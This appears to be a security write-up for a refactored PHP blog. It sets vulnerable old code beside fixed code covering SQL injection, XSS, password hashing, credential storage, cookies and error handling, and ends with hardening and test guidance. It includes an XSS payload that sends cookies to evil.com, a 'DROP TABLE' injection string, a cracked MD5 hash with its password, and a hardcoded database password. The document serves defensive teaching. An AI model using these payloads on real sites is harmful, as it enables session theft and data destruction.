# Security Implementation Details

This document details the security improvements implemented in the modernized PHP blog application.

## Vulnerabilities Fixed

### 1. SQL Injection (Critical)

**Old Code (Vulnerable):**
```php
$result = mysql_query("INSERT INTO posts (title,text) VALUES ('".$title."', '".$text."')");
```

**Issue**: Direct string concatenation allows SQL injection.

**Attack Example**:
```
Title: '); DROP TABLE posts; --
```

**New Code (Secure):**
```php
$this->db->query(
    "INSERT INTO posts (title, text) VALUES (:title, :text)",
    [':title' => $title, ':text' => $text]
);
```

**Protection**: PDO prepared statements separate SQL from data.

### 2. Cross-Site Scripting - XSS (High)

**Old Code (Vulnerable):**
```php
echo "<h1>".$row['title']."</h1>";
echo "<p>".$row['text']."</p>";
```

**Issue**: Raw output allows JavaScript injection.

**Attack Example**:
```
Title: <script>document.location='http://evil.com?cookie='+document.cookie</script>
```

**New Code (Secure):**
```php
echo "<h1>" . htmlspecialchars($post['title'], ENT_QUOTES, 'UTF-8') . "</h1>";
echo "<p>" . htmlspecialchars($post['text'], ENT_QUOTES, 'UTF-8') . "</p>";
```

**Protection**: All output is HTML-escaped.

### 3. Weak Password Storage (High)

**Old Code (Vulnerable):**
```php
$password = "3bc2e28ca8940090c3d80c851784a5d5"; // MD5 hash
if (MD5($_POST['password']) == $password) {
    $logged = true;
}
```

**Issues**:
- MD5 is cryptographically broken
- No salt (rainbow table attacks possible)
- Fast hashing (brute force feasible)

**Attack**: MD5 hash `3bc2e28ca8940090c3d80c851784a5d5` = "roberto" (cracked in seconds)

**New Code (Secure):**
```php
$adminPasswordHash = $this->config->get('ADMIN_PASSWORD_HASH');
if (password_verify($password, $adminPasswordHash)) {
    // login successful
}
```

**Protection**:
- Bcrypt algorithm (designed for passwords)
- Automatic salting
- Adaptive cost factor (resistant to brute force)
- Built-in timing attack protection

### 4. Credential Exposure (High)

**Old Code (Vulnerable):**
```php
mysql_connect('localhost', 'root', 'macbook');
```

**Issues**:
- Credentials in source code
- Exposed in version control
- Visible to anyone with code access
- Can't change without code modification

**New Code (Secure):**
```php
$config = Config::getInstance()->getDbConfig();
// Loaded from .env file
```

**Protection**:
- Credentials in `.env` file
- `.env` excluded from version control
- Can be changed without code modification
- Different credentials per environment

### 5. Insecure Session/Cookie Handling (Medium)

**Old Code (Vulnerable):**
```php
setcookie("username", "roberto");
```

**Issues**:
- No HttpOnly flag (accessible to JavaScript)
- No SameSite protection (CSRF vulnerable)
- No Secure flag (can be intercepted over HTTP)

**New Code (Secure):**
```php
setcookie('username', $username, [
    'expires' => 0,
    'path' => '/',
    'secure' => filter_var($this->config->get('SESSION_COOKIE_SECURE'), FILTER_VALIDATE_BOOLEAN),
    'httponly' => true,
    'samesite' => 'Strict'
]);
```

**Protection**:
- HttpOnly: Prevents XSS cookie theft
- SameSite=Strict: Prevents CSRF attacks
- Secure flag: HTTPS-only (when enabled)

### 6. Missing Input Validation (Medium)

**Old Code (Vulnerable):**
```php
$title = $_POST['title'];
$text = $_POST['text'];
add_new_post($title, $text);
```

**Issues**:
- No validation
- No sanitization
- Trusts all input

**New Code (Secure):**
```php
public function addPost($title, $text)
{
    if (empty($title) || empty($text)) {
        throw new \InvalidArgumentException("Title and text cannot be empty.");
    }
    
    $title = $this->sanitize($title);
    $text = $this->sanitize($text);
    // ... prepared statement
}

private function sanitize($input)
{
    $input = trim($input);
    $input = stripslashes($input);
    $input = htmlspecialchars($input, ENT_QUOTES, 'UTF-8');
    return $input;
}
```

**Protection**:
- Validation (empty checks)
- Sanitization (trim, stripslashes, htmlspecialchars)
- Type checking
- Exception handling

### 7. Information Disclosure (Low)

**Old Code (Vulnerable):**
```php
echo mysql_error();
```

**Issue**: Exposes database structure and errors to users.

**New Code (Secure):**
```php
} catch (PDOException $e) {
    error_log("Query failed: " . $e->getMessage());
    throw new \RuntimeException("Database query failed.");
}
```

**Protection**:
- Sensitive errors logged (server-side)
- Generic messages shown to users
- No database structure exposed

## Security Features Implemented

### 1. PDO with Prepared Statements

**Files**: `src/Database.php`, `src/Post.php`

**Benefits**:
- Automatic SQL escaping
- Type-safe parameters
- Protection against SQL injection
- Performance (query plan caching)

**Configuration**:
```php
PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION,
PDO::ATTR_DEFAULT_FETCH_MODE => PDO::FETCH_ASSOC,
PDO::ATTR_EMULATE_PREPARES => false  // Real prepared statements
```

### 2. Password Hashing with Bcrypt

**File**: `src/Auth.php`

**Implementation**:
```php
// Hashing
$hash = password_hash($password, PASSWORD_DEFAULT);

// Verification
password_verify($password, $hash);
```

**Properties**:
- Algorithm: Bcrypt (default)
- Cost factor: 10 (default, adjustable)
- Salt: Automatic
- Output: 60-character hash

### 3. Output Escaping

**All view files**: `index.php`, `admin/index.php`, etc.

**Method**: `htmlspecialchars($var, ENT_QUOTES, 'UTF-8')`

**Protection against**:
- XSS via user input
- XSS via database content
- HTML injection
- JavaScript injection

### 4. Environment-Based Configuration

**Files**: `.env`, `src/Config.php`

**Stored securely**:
- Database credentials
- Admin credentials
- Session configuration
- Application settings

**Not in version control**: `.env` in `.gitignore`

### 5. Secure Session Management

**File**: `src/Auth.php`

**Features**:
- Session regeneration on login
- Secure cookie parameters
- Session validation
- Proper cleanup on logout

### 6. Input Validation & Sanitization

**File**: `src/Post.php`, `src/Auth.php`

**Layers**:
1. Client-side: HTML5 `required` attributes
2. Server-side: Empty checks, type validation
3. Sanitization: `trim()`, `stripslashes()`, `htmlspecialchars()`
4. Database: Prepared statements

### 7. Error Handling

**All classes**

**Strategy**:
- Try-catch blocks for exceptions
- Logging: `error_log()` for sensitive errors
- User messages: Generic, non-revealing
- No stack traces in production

## Security Configuration

### Recommended .env Settings

```env
# For production with HTTPS
SESSION_COOKIE_SECURE=true
SESSION_COOKIE_HTTPONLY=true
SESSION_COOKIE_SAMESITE=Strict

# For development without HTTPS
SESSION_COOKIE_SECURE=false
SESSION_COOKIE_HTTPONLY=true
SESSION_COOKIE_SAMESITE=Strict
```

### File Permissions

```bash
# Application files
chmod 644 *.php
chmod 755 *.sh
chmod 644 composer.json

# Configuration
chmod 600 .env
chmod 644 .env.example

# Directories
chmod 755 src/ admin/ vendor/
```

### Web Server Configuration

**Apache (.htaccess):**
```apache
# Prevent .env access
<Files .env>
    Order allow,deny
    Deny from all
</Files>

# Prevent directory listing
Options -Indexes

# Force HTTPS (production)
# RewriteEngine On
# RewriteCond %{HTTPS} off
# RewriteRule ^(.*)$ https://%{HTTP_HOST}%{REQUEST_URI} [L,R=301]
```

**Nginx:**
```nginx
# Prevent .env access
location ~ /\.env {
    deny all;
    return 404;
}

# Force HTTPS (production)
# server {
#     listen 80;
#     return 301 https://$server_name$request_uri;
# }
```

## Security Testing

### Manual Tests

1. **SQL Injection Test**:
   ```
   Title: ' OR '1'='1
   Text: '; DROP TABLE posts; --
   ```
   Expected: Input saved safely, no SQL errors

2. **XSS Test**:
   ```
   Title: <script>alert('XSS')</script>
   Text: <img src=x onerror="alert('XSS')">
   ```
   Expected: Rendered as text, not executed

3. **Authentication Test**:
   - Try wrong password: Should fail
   - Try SQL injection in login: Should fail safely
   - Check cookie flags in browser dev tools

### Automated Testing

```bash
# Basic functionality
php test_basic.php

# Check PHP syntax
find . -name "*.php" -exec php -l {} \;

# Security scan (if available)
# composer require --dev vimeo/psalm
# vendor/bin/psalm
```

## Remaining Considerations

### Not Yet Implemented

1. **CSRF Protection**: Add tokens to forms
2. **Rate Limiting**: Prevent brute force attacks
3. **Content Security Policy**: HTTP header to prevent XSS
4. **Password Complexity**: Enforce strong passwords
5. **Account Lockout**: After X failed login attempts
6. **Audit Logging**: Log security events
7. **Two-Factor Authentication**: Additional security layer
8. **Regular Expressions**: Validate input formats
9. **File Upload Security**: If adding file uploads
10. **Database Backup**: Automated backups

### Best Practices to Follow

1. **Keep dependencies updated**: Run `composer update` regularly
2. **Monitor error logs**: Check for suspicious activity
3. **Use HTTPS**: Enable in production
4. **Regular security audits**: Review code periodically
5. **Principle of least privilege**: Limit database user permissions
6. **Input validation**: Never trust user input
7. **Output escaping**: Always escape output
8. **Security headers**: Add X-Frame-Options, X-Content-Type-Options, etc.

## Incident Response

If a security issue is discovered:

1. **Assess impact**: What data could be affected?
2. **Patch immediately**: Fix the vulnerability
3. **Review logs**: Check for exploitation
4. **Notify users**: If data was compromised
5. **Update credentials**: Especially if exposed
6. **Document**: Record the issue and fix
7. **Prevent recurrence**: Update security practices

## References

- [OWASP Top 10](https://owasp.org/www-project-top-ten/)
- [PHP Security Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/PHP_Configuration_Cheat_Sheet.html)
- [PDO Documentation](https://www.php.net/manual/en/book.pdo.php)
- [Password Hashing](https://www.php.net/manual/en/function.password-hash.php)
- [Session Security](https://www.php.net/manual/en/session.security.php)
